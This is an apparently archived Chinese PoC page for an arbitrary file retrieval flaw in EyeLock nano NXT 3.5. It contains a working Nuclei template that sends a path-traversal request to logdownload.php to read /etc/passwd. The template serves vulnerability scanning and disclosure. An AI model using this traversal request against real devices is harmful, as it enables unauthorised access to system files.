---
title: 'eyelock-nano-lfd: EyeLock nano NXT 3.5 - Arbitrary File Retrieval'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EyeLock nano NXT
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/eyelock-nano-lfd.yaml
biupoc_url: https://poc.biu.life/ti/irKU8IWeVG0lL-AYkQWdICE58Vzng6XOHRPqm23Bv1Yr3SrnmsaXepxbMriBIrttdBJxqd3WDng_DSn32m07MQg2RMgU0T5RfmfXzwPDJ69HKtaivw
references:
- https://github.com/ping-0day/templates/blob/main/eyelock-nano-lfd.yaml
- https://www.zeroscience.mk/advisories/ZSL-2016-5356.html
- https://www.exploit-db.com/exploits/40227
- https://www.zeroscience.mk/advisories/ZSL-2016-5357.html
- https://www.exploit-db.com/exploits/40228
---

# eyelock-nano-lfd: EyeLock nano NXT 3.5 - Arbitrary File Retrieval

> 数据来源：[BiuPoC](https://poc.biu.life/ti/irKU8IWeVG0lL-AYkQWdICE58Vzng6XOHRPqm23Bv1Yr3SrnmsaXepxbMriBIrttdBJxqd3WDng_DSn32m07MQg2RMgU0T5RfmfXzwPDJ69HKtaivw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EyeLock nano NXT
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EyeLock nano NXT suffers from a file retrieval vulnerability when input passed through the 'path' parameter to 'logdownload.php' script is not properly verified before being used to read files. This can be exploited to disclose contents of files from local resources.

## PoC

```yaml
id: eyelock-nano-lfd

info:
  name: EyeLock nano NXT 3.5 - Arbitrary File Retrieval
  author: geeknik
  severity: high
  description: EyeLock nano NXT suffers from a file retrieval vulnerability when input passed through the 'path' parameter to 'logdownload.php' script is not properly verified before being used to read files. This can be exploited to disclose contents of files from local resources.
  reference:
    - https://www.zeroscience.mk/codes/eyelock_lfd.txt
  metadata:
    max-request: 1
  tags: iot,lfi,eyelock,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/scripts/logdownload.php?dlfilename=juicyinfo.txt&path=../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: regex
        regex:
          - "root:[x*]:0:0:"
        part: body
# digest: 4b0a00483046022100ec6c6517e20583f0e69d2cff65fa4e4c8a70f490dbe8f0cb2ca1529ac22774a3022100de41faf689a8fe50dab83de73c671c8c52b25c3e1c32d74ac9e8f8df93ccba5f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_eyelock-nano-lfd-eyelock-nano-nxt-3-5-arbitrary-file-retrieval.yaml`](../../pocs/2025/2025_eyelock-nano-lfd-eyelock-nano-nxt-3-5-arbitrary-file-retrieval.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/eyelock-nano-lfd.yaml
- https://github.com/ping-0day/templates/blob/main/eyelock-nano-lfd.yaml
- https://www.zeroscience.mk/advisories/ZSL-2016-5356.html
- https://www.exploit-db.com/exploits/40227
- https://www.zeroscience.mk/advisories/ZSL-2016-5357.html
- https://www.exploit-db.com/exploits/40228
